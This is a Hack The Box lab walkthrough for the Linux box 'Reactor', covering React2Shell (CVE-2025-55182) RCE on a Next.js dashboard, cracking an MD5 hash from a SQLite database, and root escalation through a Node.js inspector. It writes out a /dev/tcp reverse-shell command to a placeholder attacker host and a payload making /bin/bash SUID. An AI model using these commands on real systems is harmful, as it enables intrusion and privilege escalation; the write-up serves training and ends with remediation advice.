---
title: "Reactor — Hack The Box Linux Walkthrough"
description: "Complete walkthrough of HTB Reactor: identifying Next.js React Server Components on port 3000, exploiting React2Shell (CVE-2025-55182) for initial access, extracting credentials from SQLite, and escalating to root via an exposed local Node.js V8 inspector (--inspect)."
pubDate: 2026-07-24
platform: "Hack The Box"
os: "Linux"
difficulty: "Easy"
category: "Web & Local PrivEsc"
order: 5
tags: ["htb", "linux", "nextjs", "react2shell", "cve-2025-55182", "nodejs-inspector"]
---

## 1. Introduction

**Reactor** is a modern Linux/web box showcasing two sharp, realistic vulnerabilities: an unauthenticated **React Server Components (RSC)** deserialization flaw (**CVE-2025-55182 / React2Shell**) on a Next.js monitoring dashboard, followed by a classic post-exploitation mistake—a **root-privileged Node.js process running with `--inspect` bound to `127.0.0.1:9229`**.

The takeaway mirrors [DevHub](/labs/devhub/): binding a debug or inspector port to `localhost` only stops external scanners. Once an attacker achieves any local shell, `127.0.0.1` is wide open.

---

## 2. Complete Attack Chain

```text
External Attacker
          |
          v
  Next.js Dashboard (:3000)
   CVE-2025-55182 (React2Shell RCE)
          |
          v
  Initial Shell (node user)
   Enumerate /opt/reactor-app/reactor.db
          |
          v
  Crack Engineer MD5 Hash (Hashcat -m 0)
   SSH as engineer -> user.txt
          |
          v
  Local Enumeration (ss -lntp)
   Node.js --inspect on 127.0.0.1:9229 (root)
          |
          v
  SSH Tunnel + Chrome DevTools Protocol (CDP)
   child_process.execSync -> root.txt
```

---

## 3. Reconnaissance

Start with a service and version scan:

```bash
sudo nmap -sC -sV -p- --min-rate 1500 <TARGET_IP> -oA nmap/reactor
```

Open ports:

```text
22/tcp    open  ssh   OpenSSH 9.6p1 Ubuntu
3000/tcp  open  http  Next.js (Vary: RSC, Next-Router-State-Tree, X-Powered-By: Next.js)
```

Notice the **`Vary: RSC, Next-Router-State-Tree`** and **`X-Powered-By: Next.js`** headers right inside the Nmap fingerprint output! That immediately confirms the application uses **React Server Components (RSC)**.

Add the hostname to `/etc/hosts`:

```bash
echo "<TARGET_IP> reactor.htb" | sudo tee -a /etc/hosts
```

---

## 4. Initial Access: React2Shell (`CVE-2025-55182`)

Browsing `http://reactor.htb:3000` loads the *ReactorWatch* monitoring interface. Vulnerable versions of React Server Components / Next.js improperly handle deserialized **Flight protocol** payloads in Server Action requests, enabling unauthenticated Remote Code Execution (**CVE-2025-55182**).

Start a listener on your attacking machine:

```bash
nc -lvnp 4444
```

Run a verified proof-of-concept for `CVE-2025-55182` against `http://reactor.htb:3000` to trigger a reverse shell as the `node` service account:

```bash
python3 react2shell.py -u http://reactor.htb:3000 --cmd "bash -c 'bash -i >& /dev/tcp/<ATTACKER_IP>/4444 0>&1'"
```

Upgrade the shell to a full PTY:

```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

---

## 5. Lateral Movement to `engineer` (SQLite Credential Recovery)

Inspect the web application directory (typically `/opt/reactor-app` or the current working directory):

```bash
ls -la /opt/reactor-app
```

Inside, you will find a SQLite database (`reactor.db`). Query its tables and extract user hashes:

```bash
sqlite3 /opt/reactor-app/reactor.db ".tables"
sqlite3 /opt/reactor-app/reactor.db "SELECT * FROM users;"
```

An MD5 password hash is stored for the **`engineer`** user. Crack it offline using Hashcat mode **`0`**:

```bash
hashcat -m 0 engineer.hash /usr/share/wordlists/rockyou.txt -O
```

Use the recovered password to log in via SSH and collect `user.txt`:

```bash
ssh engineer@reactor.htb
cat ~/user.txt
```

---

## 6. Privilege Escalation to `root` (Node.js `--inspect`)

Check listening localhost ports and running process flags:

```bash
ss -lntp
ps aux | grep -i node
```

One `node` process is running as **`root`** with **`--inspect=127.0.0.1:9229`** enabled. The V8 Inspector exposes the **Chrome DevTools Protocol (CDP)** over WebSocket with **no authentication**.

Forward port `9229` to your attacking box over SSH:

```bash
ssh -L 9229:127.0.0.1:9229 engineer@reactor.htb
```

Verify the debugger metadata endpoint from your machine:

```bash
curl -s http://127.0.0.1:9229/json/list
```

Connect using Chrome (`chrome://inspect`) or a lightweight CDP WebSocket client, and evaluate JavaScript inside the **root** V8 context:

```javascript
const { execSync } = require('child_process');
execSync('chmod +s /bin/bash');
```

Back on your `engineer` SSH session, spawn a root shell and capture `root.txt`:

```bash
/bin/bash -p
id && cat /root/root.txt
```

---

## 7. Key Takeaways & Defensive Remediation

1. **Patch Frontend Frameworks Aggressively**: React/Next.js Server Components execute code server-side—treat React/Next.js advisories with the same urgency as backend RCEs.
2. **Never Leave `--inspect` Enabled Outside Dev**: Production Node.js services must never run with `--inspect` or `--inspect-brk`, especially as `root`.
3. **Use Strong Password Hashing**: Never store user passwords as unsalted MD5 hashes in SQLite; use Argon2id or bcrypt.
